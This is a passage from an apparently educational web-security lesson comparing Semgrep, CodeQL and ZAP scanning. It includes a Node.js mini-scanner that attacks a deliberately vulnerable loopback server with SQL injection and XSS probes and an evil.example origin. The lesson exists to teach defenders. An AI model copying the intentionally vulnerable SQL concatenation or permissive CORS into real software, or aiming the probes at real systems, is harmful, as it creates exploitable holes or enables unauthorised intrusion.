<p class="lead">In <a href="/courses/web-security/learn?lessonSlug=sec-10-1-checklist">Lesson 10.1</a>, you built a fast executable checklist using <code>git grep</code>, <code>curl</code>, and small Node.js scripts. Regular expressions are great for obvious traps, yet they break down the moment tainted input passes through two helper functions, or when an <code>nginx</code> reverse proxy silently strips a security header at runtime. In this lesson, you will learn how three industry-standard security scanners complement each other — <strong>Semgrep</strong> (structural AST static analysis), <strong>CodeQL</strong> (semantic data-flow / taint analysis), and <strong>ZAP</strong> (dynamic black-box HTTP scanning) — run four local pure-Node.js demos reproducing how they work, read a real <strong>SARIF 2.1.0</strong> report, and triage <strong>false positives</strong> without leaving dangerous blind spots.</p>

<h3>1. Three inspectors for one building: ZAP vs. Semgrep vs. CodeQL</h3>
<p>Before touching commands or YAML configs, picture inspecting a newly constructed apartment building before residents move in. One inspector alone cannot catch every defect, so teams hire three specialists with completely different tools:</p>
<ul>
<li><strong>Semgrep (Pattern-based SAST — Static Application Security Testing):</strong> An inspector holding a sharp ruler over the architectural blueprints. Semgrep parses source code into an <strong>AST (Abstract Syntax Tree)</strong> — understanding variables, function calls, and comments instead of treating code as dumb text — and matches structural rules in seconds. It excels at fast Pull Request feedback and enforcing custom company policies (like <em>"every upload call must go through our safe content-type helper"</em>).</li>
<li><strong>CodeQL (Semantic Data-Flow / Taint-Tracking SAST):</strong> A plumbing engineer who turns the entire codebase into a queryable relational database and traces water pipes across <strong>multiple functions and files</strong>. It tracks untrusted data from a <strong>source</strong> (like <code>req.query.keyword</code>), checks whether it passes through a <strong>sanitiser / barrier</strong> (like <code>Number.parseInt</code> or a parameterised query), and flags it when tainted data reaches a dangerous <strong>sink</strong> (like raw SQL execution or shell commands).</li>
<li><strong>ZAP (DAST — Dynamic Application Security Testing):</strong> Originally founded under OWASP in 2010 and now maintained by the ZAP project at <code>zaproxy.org</code> (still widely known as OWASP ZAP), ZAP is the inspector standing <em>outside</em> the powered-on building, pushing doors, rattling locks, and checking exit signs. It never reads your source code — it sends real HTTP requests to your running app (including <code>nginx</code>, middleware, cookies, and database responses) and catches runtime/deployment bugs that static scanners cannot see.</li>
</ul>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-10-2-cong-cu-a1.webp" alt="Three engineers inspecting one building from different angles: blueprint pattern check (Semgrep), cross-floor pipe tracing through a filter (CodeQL), and outside lock and door testing (ZAP)"></p>
<p><em>Left:</em> Semgrep inspects code structure directly from source files. <em>Middle:</em> CodeQL traces untrusted data across files and checks whether a filter/sanitiser neutralises it before a dangerous sink. <em>Right:</em> ZAP probes the live HTTP surface from outside, catching headers, cookies, CORS, XSS, and SQLi in the deployed stack.</p>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Semgrep · AST Pattern SAST</span><span class="lz-v">Reads source code (no build/server needed). Runs in seconds on every PR. Great for framework pitfalls, unsafe sinks, and custom team rules.</span></div>
<div class="lz-layer"><span class="lz-k">CodeQL · Semantic Data-Flow SAST</span><span class="lz-v">Compiles/extracts a code database and runs deep cross-file taint queries. Runs in minutes on GitHub Actions. Catches multi-hop injection &amp; SSRF flows.</span></div>
<div class="lz-layer"><span class="lz-k">ZAP · Runtime HTTP DAST</span><span class="lz-v">Tests a live running app over HTTP/HTTPS (Passive + Active scans). Catches missing headers, cookie flags, permissive CORS, reflected XSS, and live SQLi behind real proxies.</span></div>
</div>

<table>
<thead>
<tr><th>Dimension</th><th>Semgrep (SAST)</th><th>CodeQL (SAST)</th><th>ZAP (DAST)</th></tr>
</thead>
<tbody>
<tr><td><strong>What it inspects</strong></td><td>Source code (AST pattern mode + single-file <code>mode: taint</code> in OSS; cross-file taint in Pro)</td><td>Semantic code database across the entire repository</td><td>Live running web app / API over HTTP(S)</td></tr>
<tr><td><strong>Needs running server?</strong></td><td>No</td><td>No (compiled languages like Java need build or <code>build-mode: none</code>)</td><td>Yes (local Docker or staging URL)</td></tr>
<tr><td><strong>Typical speed</strong></td><td>Seconds (ideal for every PR / IDE)</td><td>Minutes (PRs &amp; scheduled scans)</td><td>Baseline passive: ~1–2 min; Full active scan: 10–60+ min</td></tr>
<tr><td><strong>Strongest at</strong></td><td>Fast feedback, custom org rules, blocking banned APIs</td><td>Multi-file source-to-sink flows (SQLi, XSS, path traversal, SSRF)</td><td>Real headers, cookies, CORS, <code>nginx</code> misconfigs, live XSS/SQLi</td></tr>
<tr><td><strong>Biggest blind spot</strong></td><td>Complex cross-file flows (OSS), runtime proxy/config issues</td><td>Runtime config/headers, business logic, custom auth rules</td><td>Unvisited/authenticated routes without login config, dead code, business logic</td></tr>
<tr><td><strong>OWASP Top 10:2025 fit</strong></td><td>A05 Injection, A04 Crypto, A02 Misconfig, custom A01 guards</td><td>A05 Injection, A01 SSRF/Path Traversal, A04 Crypto</td><td>A02 Security Misconfiguration, A05 Injection/XSS, A07 Session cookies</td></tr>
</tbody>
</table>

<p>Consider three everyday "what if" situations you will encounter on a student capstone (SWP391), your personal VPS deployment, or an OJT internship:</p>
<ul>
<li><strong>What if you turn on every Semgrep and CodeQL rule in blocking mode on day one?</strong> Hundreds of low-priority warnings flood your team's Pull Requests. Within a week, teammates suffer <strong>alert fatigue</strong>, slap <code>// nosemgrep</code> on everything without reading, or ask the lead to turn the scanner off.</li>
<li><strong>What if you run ZAP's Active Scan against your live production site?</strong> Active Scan sends thousands of attack payloads to every form and query string — it can insert garbage records into your real database, trigger password-reset or order emails, trip rate limiters, and degrade performance for real users.</li>
<li><strong>What if Semgrep, CodeQL, and ZAP all report <code>0 alerts</code>?</strong> Does that mean your app is 100% secure? <strong>No.</strong> Scanners have <strong>false negatives</strong>: they do not understand your business rules (for example, whether student A should be allowed to cancel student B's room booking).</li>
</ul>

<div class="note-ct"><strong>What scanners would catch — and miss — in a real student production project:</strong> Looking back at documented findings from a real student web project in production makes the boundary between scanners and humans unmistakable. <strong>What scanners catch well — <em>when you write custom rules</em>:</strong> Generic out-of-the-box SAST rules rarely flag non-constant-time token comparisons, and default secret scanners often do not recognise a generically named third-party key like Giphy's. However, all three of these findings are caught reliably if your team adds small <em>custom Semgrep rules</em>: (1) requiring internal token checks (like <code>X-Internal-Token</code> on the <code>/role</code> route) to go through <code>timingSafeEqual</code> instead of <code>===</code>; (2) forbidding client-exposed <code>NEXT_PUBLIC_*KEY</code> / <code>NEXT_PUBLIC_*SECRET</code> environment variables (such as <code>NEXT_PUBLIC_GIPHY_API_KEY</code>); and (3) requiring every <code>PutObjectCommand</code> / presigned-URL upload path to wrap client-supplied <code>ContentType</code> in <code>safePresignContentType()</code> / <code>assertSafeUploadType</code> — which would have flagged both unguarded routes automatically, even though a misleading code comment claimed uploads were checked everywhere. <strong>What scanners miss (requiring manual review in Lesson 10.3 &amp; auth tests in Lesson 3.4):</strong> (1) OAuth pre-account hijacking where merging OAuth into an unverified email account kept the attacker's earlier password; (2) changing a password incrementing <code>roleVersion</code> while REST/refresh handlers never checked <code>roleVersion</code>; and (3) Socket.IO broadcasting an offline status to a newly blocked user because the recipient list was cached at connect time.</div>

<h3>2. The attacker's angle: real breaches where scanners either caught — or missed — the flaw</h3>
<p>Automated scanners are not academic toys; major breaches show both why they matter and how zero-days or misconfigured scanner scope leave fatal gaps:</p>
<ul>
<li><strong>MOVEit Transfer (2023 — <code>CVE-2023-34362</code>, Progress Software):</strong> A critical SQL injection zero-day in a widely deployed third-party managed file transfer product was exploited at scale before a patch existed, impacting <strong>thousands of organisations</strong> (around 2,700 across multiple incident trackers). <em>Scanner takeaway:</em> Your own SAST/DAST pipeline cannot inspect a third-party vendor's closed source code or flag an undisclosed zero-day ahead of time — so for third-party products you must shrink your exposed attack surface, watch advisories, and patch rapidly. By contrast, taint-tracking SAST (like CodeQL) and DAST shine on <strong>first-party code your own team writes</strong> — catching SQLi rules on your own handlers (like <code>handleSearch</code> in Demo 2 below) before code ever ships.</li>
<li><strong>Equifax (2017 — <code>CVE-2017-5638</code>, Apache Struts):</strong> According to U.S. Congressional and Government Accountability Office (GAO) reports, an internal vulnerability scan ran <em>after</em> the Apache Struts patch was published — yet it missed the vulnerable dispute portal because the scanner was pointed at the wrong directory/scope. <em>Scanner takeaway:</em> A scanner can only find bugs in paths it actually reaches. Unscanned microservices, forgotten staging subdomains, or unauthenticated ZAP scans that stop at the login page create a false sense of safety.</li>
<li><strong>Log4Shell (2021 — <code>CVE-2021-44228</code>, Apache Log4j2):</strong> Untrusted HTTP headers (such as <code>User-Agent</code>) flowed straight into <code>logger</code> calls, triggering remote JNDI lookups and full Remote Code Execution. <em>Scanner takeaway:</em> No single tool covers everything — SCA (dependency scanning from <a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">Lesson 8.1</a>) catches the vulnerable library version, SAST traces untrusted headers flowing into dangerous sinks, and DAST probes live endpoints with safe detection payloads.</li>
</ul>

<h3>3. Running ZAP on a test app: Passive Scan vs. Active Scan</h3>
<p>Before running any dynamic probe, lock in the golden rule of ethical security testing:</p>
<div class="callout warn"><strong>Ethics &amp; safety rule for all scanner demos:</strong> Every DAST demo in this lesson runs strictly against temporary servers we start on <code>127.0.0.1</code> (loopback) and shut down immediately in <code>finally</code>. When you run real ZAP via Docker, point it <strong>only</strong> at a local lab app (such as OWASP Juice Shop from <a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">Lesson 0.1</a> or your own localhost/staging container) — never scan production or any third-party site without explicit written authorisation.</div>

<p>ZAP operates in two fundamentally different modes that every developer must distinguish:</p>
<ol>
<li><strong>Passive Scan (safe, read-only observation):</strong> ZAP sends normal requests (or sits as a proxy while you browse/run end-to-end tests) and inspects the HTTP responses <em>without</em> injecting attack strings. It flags missing CSP, missing <code>X-Content-Type-Options: nosniff</code>, cookies lacking <code>HttpOnly</code> / <code>SameSite</code>, leaked <code>X-Powered-By</code> headers, and permissive CORS reflection. Because it does not attack, Passive Scan (<code>zap-baseline.py</code>) is safe to run in CI against a staging environment.</li>
<li><strong>Active Scan (controlled attack probing):</strong> ZAP intentionally mutates query parameters, headers, JSON fields, and form inputs with test payloads for SQL injection, Reflected XSS, path traversal, and command injection, then inspects whether the app leaks errors, reflects unescaped HTML, or returns anomalous rows. Active Scan (<code>zap-full-scan.py</code>) must <strong>only</strong> run against isolated local or disposable staging environments with dummy data.</li>
</ol>

<p>On your own machine with Docker installed (<a href="/courses/docker">Docker course</a>), this is how you run the official ZAP Docker image against a local test app on port 3000 <em>(illustrative Docker commands — not executed in this Node-only lesson; note that <code>zap-baseline.py</code> natively supports <code>-r</code> HTML, <code>-J</code> JSON, <code>-x</code> XML, and <code>-w</code> Markdown, not SARIF directly)</em>:</p>
<pre><code class="language-bash"><span class="tok-comment"># 1. Start a real local test app (OWASP Juice Shop from Lesson 0.1) on loopback only</span>
docker run --rm -d --name juice-shop -p 127.0.0.1:3000:3000 bkimminich/juice-shop

<span class="tok-comment"># 2. Run REAL ZAP Passive Baseline Scan (safe for local/staging CI; ~1-2 minutes)</span>
<span class="tok-comment"># On macOS/Windows Docker Desktop, host.docker.internal reaches localhost on your host.</span>
<span class="tok-comment"># On Linux, replace host.docker.internal with 127.0.0.1 and add --network host.</span>
docker run --rm -t -v "&#36;(pwd)/zap-reports:/zap/wrk/:rw" &#92;
  ghcr.io/zaproxy/zaproxy:stable zap-baseline.py &#92;
  -t http://host.docker.internal:3000 &#92;
  -r zap-baseline.html -J zap-baseline.json
echo "ZAP exit code: &#36;?"

<span class="tok-comment"># 3. Full Active Scan (ONLY on disposable local/staging app with dummy DB!)</span>
docker run --rm -t -v "&#36;(pwd)/zap-reports:/zap/wrk/:rw" &#92;
  ghcr.io/zaproxy/zaproxy:stable zap-full-scan.py &#92;
  -t http://host.docker.internal:3000 &#92;
  -r zap-full.html</code></pre>

<div class="callout warn"><strong>Mini-DAST below is only a simulation — try real <code>zap-baseline.py</code> on Juice Shop and check its exit code!</strong> Demo 1 below is a pure-Node.js toy scanner built to show how Passive and Active checks work under the hood; it is <em>not</em> real ZAP. On your own machine with Docker, run the real <code>zap-baseline.py</code> command above against OWASP Juice Shop and inspect <code>echo &#36;?</code> — understanding <code>zap-baseline.py</code> exit codes is what lets you turn ZAP into a real CI gate:
<ul>
<li><code>0</code> = <strong>Clean (PASS)</strong> — zero <code>FAIL</code> and zero <code>WARN</code> alerts.</li>
<li><code>1</code> = <strong>FAIL</strong> — at least one alert was configured as <code>FAIL</code> in your rules config file (<code>-c zap.conf</code>). This fails the CI job.</li>
<li><code>2</code> = <strong>WARN</strong> — at least one <code>WARN</code> alert and zero <code>FAIL</code>s. By default, <code>zap-baseline.py</code> marks every finding as <code>WARN</code>, so scanning Juice Shop typically exits with <code>2</code>! In CI, pass <code>-I</code> if you want warnings not to fail the build while keeping rules promoted to <code>FAIL</code> via <code>-c</code> blocking.</li>
<li><code>3</code> = <strong>Other failure / execution error</strong> — the scan could not run or complete properly (for example, invalid CLI arguments, unreachable target URL, or a runtime error).</li>
</ul>
</div>

<p>To <em>see</em> the Passive + Active inspection mechanics line-by-line without waiting for a container image, run Demo 1 below. It spins up a deliberately vulnerable HTTP + SQLite app on <code>127.0.0.1:18561</code> and a hardened version on <code>127.0.0.1:18562</code>, then runs a 2-phase Passive + Active mini-DAST simulator against both.</p>
<p><em>Quick Node.js syntax note:</em> <code>DatabaseSync</code> from <code>node:sqlite</code> is built into Node.js (usable without flags starting in Node 22.13 / 23.4; Node 22.5–22.12 requires <code>--experimental-sqlite</code>), and <code>encodeURIComponent(probe)</code> safely URL-encodes characters like quotes, spaces, and <code>&lt;</code> / <code>&gt;</code> before placing them into a query string.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-2-cong-cu/01-mini-dast-zap-style.mjs</span>
<span class="tok-comment">// Mini DAST scanner (ZAP-style Passive + Active scan) running strictly against</span>
<span class="tok-comment">// local loopback servers on 127.0.0.1:18561 (vulnerable) and 127.0.0.1:18562 (hardened).</span>
import http from 'node:http';
import { DatabaseSync } from 'node:sqlite';

function createBooksDb() {
  const db = new DatabaseSync(':memory:');
  db.exec(&#96;
    CREATE TABLE books (id INTEGER PRIMARY KEY, title TEXT, is_public INTEGER);
    INSERT INTO books (id, title, is_public) VALUES
      (1, 'Web Security Basics', 1),
      (2, 'Node.js in Practice', 1),
      (3, 'INTERNAL_ADMIN_DRAFT_SECRET', 0);
  &#96;);
  return db;
}

function escapeHtml(value) {
  return String(value)
    .replace(/&amp;/g, '&amp;amp;')
    .replace(/&lt;/g, '&amp;lt;')
    .replace(/&gt;/g, '&amp;gt;')
    .replace(/"/g, '&amp;quot;')
    .replace(/'/g, '&amp;#39;');
}

function buildServer(hardened) {
  const db = createBooksDb();
  const ALLOWED_ORIGIN = 'https://app.labflow.local';

  const server = http.createServer((req, res) =&gt; {
    const url = new URL(req.url, 'http://127.0.0.1');
    const origin = req.headers.origin;

    if (hardened) {
      res.setHeader('Content-Security-Policy', "default-src 'self'; frame-ancestors 'none'");
      res.setHeader('X-Content-Type-Options', 'nosniff');
      res.setHeader('X-Frame-Options', 'DENY');
      if (origin === ALLOWED_ORIGIN) {
        res.setHeader('Access-Control-Allow-Origin', ALLOWED_ORIGIN);
        res.setHeader('Access-Control-Allow-Credentials', 'true');
        res.setHeader('Vary', 'Origin');
      }
    } else {
      res.setHeader('X-Powered-By', 'Express 4.18.2');
      if (origin) {
        res.setHeader('Access-Control-Allow-Origin', origin);
        res.setHeader('Access-Control-Allow-Credentials', 'true');
      }
    }

    if (url.pathname === '/') {
      const cookie = hardened
        ? 'sid=demo-session-token; Path=/; HttpOnly; SameSite=Lax'
        : 'sid=demo-session-token; Path=/';
      res.setHeader('Set-Cookie', cookie);
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
      res.end('&lt;h1&gt;LabFlow Book Portal&lt;/h1&gt;&lt;p&gt;Endpoint: /search?q=node&lt;/p&gt;');
      return;
    }

    if (url.pathname === '/search') {
      const q = url.searchParams.get('q') ?? '';
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
      const rendered = hardened ? escapeHtml(q) : q;
      res.end(&#96;&lt;html&gt;&lt;body&gt;&lt;p&gt;Results for: &#36;{rendered}&lt;/p&gt;&lt;/body&gt;&lt;/html&gt;&#96;);
      return;
    }

    if (url.pathname === '/api/books') {
      const title = url.searchParams.get('title') ?? '';
      try {
        let rows;
        if (hardened) {
          const stmt = db.prepare(
            'SELECT id, title FROM books WHERE is_public = 1 AND title LIKE ?'
          );
          rows = stmt.all(&#96;%&#36;{title}%&#96;);
        } else {
          <span class="tok-comment">// Deliberately vulnerable SQL string concatenation (for local lab demo only)</span>
          const sql = &#96;SELECT id, title FROM books WHERE is_public = 1 AND title LIKE '%&#36;{title}%'&#96;;
          rows = db.prepare(sql).all();
        }
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ count: rows.length, items: rows }));
      } catch (err) {
        res.writeHead(500, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ error: hardened ? 'Internal error' : err.message }));
      }
      return;
    }

    res.writeHead(404, { 'Content-Type': 'text/plain' });
    res.end('Not Found');
  });

  return { server, db };
}

async function runMiniZapScan(baseUrl, label) {
  const alerts = [];
  const addAlert = (phase, risk, confidence, cwe, title, url, evidence) =&gt; {
    alerts.push({ phase, risk, confidence, cwe, title, url, evidence });
  };

  <span class="tok-comment">// --- PHASE 1: PASSIVE SCAN (observes normal traffic without attack payloads) ---</span>
  const homeRes = await fetch(&#96;&#36;{baseUrl}/&#96;, {
    headers: { Origin: 'https://evil.example' },
  });
  const headers = homeRes.headers;

  if (!headers.get('content-security-policy')) {
    addAlert('PASSIVE', 'Medium', 'High', 'CWE-693', 'Content Security Policy (CSP) Header Not Set', &#96;&#36;{baseUrl}/&#96;, '(header absent)');
  }
  if ((headers.get('x-content-type-options') || '').toLowerCase() !== 'nosniff') {
    addAlert('PASSIVE', 'Low', 'Medium', 'CWE-693', 'X-Content-Type-Options Header Missing', &#96;&#36;{baseUrl}/&#96;, '(header absent)');
  }
  if (headers.get('x-powered-by')) {
    addAlert('PASSIVE', 'Low', 'Medium', 'CWE-200', 'Server Leaks Information via X-Powered-By', &#96;&#36;{baseUrl}/&#96;, &#96;X-Powered-By: &#36;{headers.get('x-powered-by')}&#96;);
  }
  const setCookie = headers.get('set-cookie') || '';
  if (setCookie &amp;&amp; !/httponly/i.test(setCookie)) {
    addAlert('PASSIVE', 'Medium', 'High', 'CWE-1004', 'Cookie Without HttpOnly Flag', &#96;&#36;{baseUrl}/&#96;, setCookie);
  }
  if (
    headers.get('access-control-allow-origin') === 'https://evil.example' &amp;&amp;
    headers.get('access-control-allow-credentials') === 'true'
  ) {
    addAlert('PASSIVE', 'High', 'High', 'CWE-942', 'Permissive CORS Reflects Arbitrary Origin with Credentials', &#96;&#36;{baseUrl}/&#96;, 'ACAO: https://evil.example + ACAC: true');
  }

  <span class="tok-comment">// --- PHASE 2: ACTIVE SCAN (sends controlled probes strictly to 127.0.0.1) ---</span>
  const xssProbe = '"&gt;&lt;zapprobe123&gt;';
  const xssUrl = &#96;&#36;{baseUrl}/search?q=&#36;{encodeURIComponent(xssProbe)}&#96;;
  const xssBody = await (await fetch(xssUrl)).text();
  if (xssBody.includes(xssProbe)) {
    addAlert('ACTIVE', 'High', 'High', 'CWE-79', 'Cross Site Scripting (Reflected)', xssUrl, xssProbe);
  }

  const normalBooks = await (await fetch(&#96;&#36;{baseUrl}/api/books?title=Node&#96;)).json();
  const sqliProbe = "' OR 1=1 --";
  const sqliUrl = &#96;&#36;{baseUrl}/api/books?title=&#36;{encodeURIComponent(sqliProbe)}&#96;;
  const sqliRes = await fetch(sqliUrl);
  const sqliBody = await sqliRes.json();
  const leakedPrivate = Array.isArray(sqliBody.items) &amp;&amp; sqliBody.items.some((b) =&gt; /INTERNAL_ADMIN/.test(b.title));
  if (sqliRes.status === 500 || leakedPrivate || (sqliBody.count &gt; normalBooks.count &amp;&amp; sqliBody.count &gt;= 3)) {
    addAlert(
      'ACTIVE',
      'High',
      'High',
      'CWE-89',
      'SQL Injection (Query Parameter title)',
      sqliUrl,
      &#96;normal_count=&#36;{normalBooks.count}, injected_count=&#36;{sqliBody.count}, leaked_private=&#36;{leakedPrivate}&#96;
    );
  }

  console.log(&#96;&#92;n=== Mini-DAST Report: &#36;{label} (&#36;{baseUrl}) ===&#96;);
  if (alerts.length === 0) {
    console.log('Alerts: 0 (PASS - no passive or active issues detected)');
    return;
  }
  const counts = { High: 0, Medium: 0, Low: 0 };
  for (const a of alerts) {
    counts[a.risk]++;
    console.log(&#96;[&#36;{a.phase}][&#36;{a.risk}][&#36;{a.cwe}] &#36;{a.title}&#96;);
    console.log(&#96;  URL: &#36;{a.url}&#96;);
    console.log(&#96;  Evidence: &#36;{a.evidence}&#96;);
  }
  console.log(&#96;Summary: &#36;{alerts.length} alerts (High: &#36;{counts.High}, Medium: &#36;{counts.Medium}, Low: &#36;{counts.Low})&#96;);
}

async function main() {
  const vuln = buildServer(false);
  const safe = buildServer(true);

  await new Promise((resolve) =&gt; vuln.server.listen(18561, '127.0.0.1', resolve));
  await new Promise((resolve) =&gt; safe.server.listen(18562, '127.0.0.1', resolve));

  try {
    await runMiniZapScan('http://127.0.0.1:18561', 'Vulnerable Local App');
    await runMiniZapScan('http://127.0.0.1:18562', 'Hardened Local App');
  } finally {
    await new Promise((resolve) =&gt; vuln.server.close(resolve));
    await new Promise((resolve) =&gt; safe.server.close(resolve));
    vuln.db.close();
    safe.db.close();
  }
}

main();</code></pre>

<p>Run <code>node chay/sec-10-2-cong-cu/01-mini-dast-zap-style.mjs</code>:</p>
<div class="out">=== Mini-DAST Report: Vulnerable Local App (http://127.0.0.1:18561) ===
[PASSIVE][Medium][CWE-693] Content Security Policy (CSP) Header Not Set
  URL: http://127.0.0.1:18561/
  Evidence: (header absent)
[PASSIVE][Low][CWE-693] X-Content-Type-Options Header Missing
  URL: http://127.0.0.1:18561/
  Evidence: (header absent)
[PASSIVE][Low][CWE-200] Server Leaks Information via X-Powered-By
  URL: http://127.0.0.1:18561/
  Evidence: X-Powered-By: Express 4.18.2
[PASSIVE][Medium][CWE-1004] Cookie Without HttpOnly Flag
  URL: http://127.0.0.1:18561/
  Evidence: sid=demo-session-token; Path=/
[PASSIVE][High][CWE-942] Permissive CORS Reflects Arbitrary Origin with Credentials
  URL: http://127.0.0.1:18561/
  Evidence: ACAO: https://evil.example + ACAC: true
[ACTIVE][High][CWE-79] Cross Site Scripting (Reflected)
  URL: http://127.0.0.1:18561/search?q=%22%3E%3Czapprobe123%3E
  Evidence: "&gt;&lt;zapprobe123&gt;
[ACTIVE][High][CWE-89] SQL Injection (Query Parameter title)
  URL: http://127.0.0.1:18561/api/books?title='%20OR%201%3D1%20--
  Evidence: normal_count=1, injected_count=3, leaked_private=true
Summary: 7 alerts (High: 3, Medium: 2, Low: 2)

=== Mini-DAST Report: Hardened Local App (http://127.0.0.1:18562) ===
Alerts: 0 (PASS - no passive or active issues detected)</div>

<p>Read every alert line closely — that is the exact anatomy of a real ZAP report: <strong>Phase</strong> (Passive vs. Active), <strong>Risk</strong> (High/Medium/Low), <strong>CWE ID</strong> (Common Weakness Enumeration — e.g., <code>CWE-79</code> for XSS, <code>CWE-89</code> for SQLi), <strong>URL</strong>, and <strong>Evidence</strong> (the exact string or anomaly proving the finding). Once we switched to parameterised SQLite queries, HTML escaping, strict CORS, hardened cookies, and baseline headers, all 7 alerts vanished.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — running ZAP Active Scan against production or an unauthorised target.</strong> Beginners sometimes point <code>zap-full-scan.py</code> at their live VPS or a university portal "just to check if it is safe." Active Scan submits forms, tests delete/update endpoints, floods logs, can corrupt live database rows, and scanning systems you do not own violates computer-crime laws and university/company policies. Keep Active Scan strictly inside local Docker or a disposable staging environment seeded with fake data; against production, use only read-only checks you own or authorised testing windows.</p></div>

<h3>4. Running Semgrep and CodeQL: from structural patterns to multi-hop taint tracking</h3>
<p>DAST can only test routes after the app is built and running. To catch bugs <em>seconds after you write them</em> inside a Pull Request, teams pair <strong>Semgrep</strong> and <strong>CodeQL</strong>.</p>

<p><strong>Semgrep</strong> reads your JavaScript/TypeScript/Java files into an AST and lets you run both community rule packs (<code>p/owasp-top-ten</code>, <code>p/javascript</code>, <code>p/typescript</code>) and your own 15-line YAML rules. Here is a real Semgrep CLI invocation plus a custom rule that directly prevents the presigned-upload mistake from the real student production incident <em>(illustrative CLI + YAML — not executed in this Node-only sandbox)</em>:</p>
<pre><code class="language-bash"><span class="tok-comment"># Run built-in OWASP + JS/TS rules plus your team's custom rules,</span>
<span class="tok-comment"># output native SARIF, and return exit code 1 when blocking findings exist (--error)</span>
semgrep scan &#92;
  --config p/owasp-top-ten &#92;
  --config p/javascript &#92;
  --config .semgrep/custom-rules.yml &#92;
  --error &#92;
  --sarif -o semgrep.sarif
echo "Semgrep exit code: &#36;?"</code></pre>
<p><em>CI gate tip:</em> By default, <code>semgrep scan</code> prints findings and still exits with <code>0</code> (leaving CI green!). Always add <strong><code>--error</code></strong> when using Semgrep as a CI gate so it exits with <code>1</code> whenever a blocking finding is detected. Try running <code>semgrep scan --config p/javascript --error ./src</code> on a local test project to see the real CLI output and exit code.</p>

<pre><code class="language-text"><span class="tok-comment"># .semgrep/custom-rules.yml — custom team guardrail (illustrative YAML)</span>
rules:
  - id: org.upload.presign-must-sanitize-content-type
    languages: [javascript, typescript]
    severity: ERROR
    message: "PutObjectCommand ContentType must pass through safePresignContentType()."
    patterns:
      - pattern: new PutObjectCommand({ ..., ContentType: &#36;CT, ... })
      - pattern-not: new PutObjectCommand({ ..., ContentType: safePresignContentType(...), ... })
    metadata:
      cwe: "CWE-434: Unrestricted Upload of File with Dangerous Type"</code></pre>
<p><em>Quick Semgrep syntax note:</em> In Semgrep YAML, <code>&#36;CT</code> is a <strong>metavariable</strong> (matches any variable or expression), <code>...</code> (ellipsis) skips irrelevant object properties, and <code>pattern-not</code> excludes the safe pattern so properly sanitised calls stay quiet. Note also that Semgrep OSS supports single-file <code>mode: taint</code> (and Semgrep Pro adds cross-file taint analysis).</p>

<p><strong>CodeQL</strong> goes even deeper on semantic data flow across your whole repository. In GitHub Actions (<a href="/courses/github-actions">GitHub Actions course</a>), you enable CodeQL with one workflow file — and GitHub automatically renders the resulting SARIF findings and step-by-step data-flow graphs inside your repository's <strong>Security &rarr; Code scanning</strong> tab <em>(illustrative GitHub Actions YAML — not executed in this sandbox)</em>:</p>
<pre><code class="language-text"><span class="tok-comment"># .github/workflows/codeql.yml (illustrative workflow)</span>
name: "CodeQL Security Scan"
on:
  push:
    branches: [ main ]
  pull_request:
    branches: [ main ]
  schedule:
    - cron: '0 2 * * 1'   <span class="tok-comment"># Weekly scan for newly published CodeQL queries</span>

jobs:
  analyze:
    runs-on: ubuntu-latest
    permissions:
      security-events: write
      contents: read
    steps:
      - uses: actions/checkout@v5
      - uses: github/codeql-action/init@v4
        with:
          languages: javascript-typescript
          queries: security-extended
      - uses: github/codeql-action/analyze@v4</code></pre>
<p><em>Version note:</em> CodeQL Action <code>@v3</code> reaches deprecation in December 2026, so new workflows should use <code>@v4</code> (and <code>actions/checkout@v5</code> or newer). Before copying any GitHub Action into a production repository, check each action's official GitHub Releases page for the latest version — and consider pinning full commit SHAs.</p>

<div class="callout warn"><strong>Simulation notice — mechanism model, NOT real Semgrep or CodeQL output:</strong> Demo 2 below uses lightweight hand-written JavaScript regex/string rules to demonstrate the conceptual difference between (1) raw regex, (2) <strong>pattern-only matching</strong> (like Semgrep's <code>pattern:</code> mode — <em>not</em> <code>mode: taint</code>), and (3) <strong>taint-flow tracking</strong> (<code>Source &rarr; Step &rarr; Barrier &rarr; Sink</code>). The <code>TP/FP/FN/TN</code> numbers on these 5 toy files are <strong>illustrative only</strong>, not a real benchmark of Semgrep vs. CodeQL. In particular, because <code>case3-taint-flow.js</code> stays inside a single file, real Semgrep OSS with a <code>mode: taint</code> rule <em>can</em> catch Case 3 (and adding <code>pattern-sanitizers</code> for <code>parseInt</code> avoids the False Positive on Case 4 as well); CodeQL's edge appears when taint spans multiple files and complex call graphs.</div>

<p>Why do companies combine AST pattern rules with taint-flow engines instead of plain regex? Run Demo 2 to watch three simulated static analysis levels — <strong>Naive Regex</strong>, <strong>Pattern-only (simulating Semgrep <code>pattern:</code> rules, not <code>mode: taint</code>)</strong>, and <strong>Taint-flow (simulating CodeQL / Semgrep <code>mode: taint</code>)</strong> — run across five toy files (direct SQLi, comment + hardcoded constant, multi-function single-file taint flow, <code>Number.parseInt</code> sanitiser barrier, and custom upload policy).</p>
<p><em>Quick JavaScript note:</em> <code>new Map()</code> stores each tainted variable along with the array of steps showing how untrusted input reached it, and <code>stripComments(code)</code> removes <code>//</code> and <code>/* ... */</code> comments just like an AST parser ignores comments automatically.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-2-cong-cu/02-ast-pattern-vs-taint-scanner.mjs</span>
<span class="tok-comment">// Educational mechanism simulation (NOT real Semgrep or CodeQL output!) comparing three</span>
<span class="tok-comment">// static analysis levels on 5 toy files:</span>
<span class="tok-comment">// (1) Naive Regex, (2) Pattern-only matching (like Semgrep &#96;pattern:&#96;, NOT &#96;mode: taint&#96;),</span>
<span class="tok-comment">// (3) Taint Flow tracking (like CodeQL, or Semgrep OSS &#96;mode: taint&#96; with &#96;pattern-sanitizers&#96;).</span>
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

const SAMPLES = {
  <span class="tok-comment">// Case 1: Direct SQLi (True Positive for all three)</span>
  'case1-direct-sqli.js': &#96;
export function searchBooks(req, db) {
  const q = req.query.q;
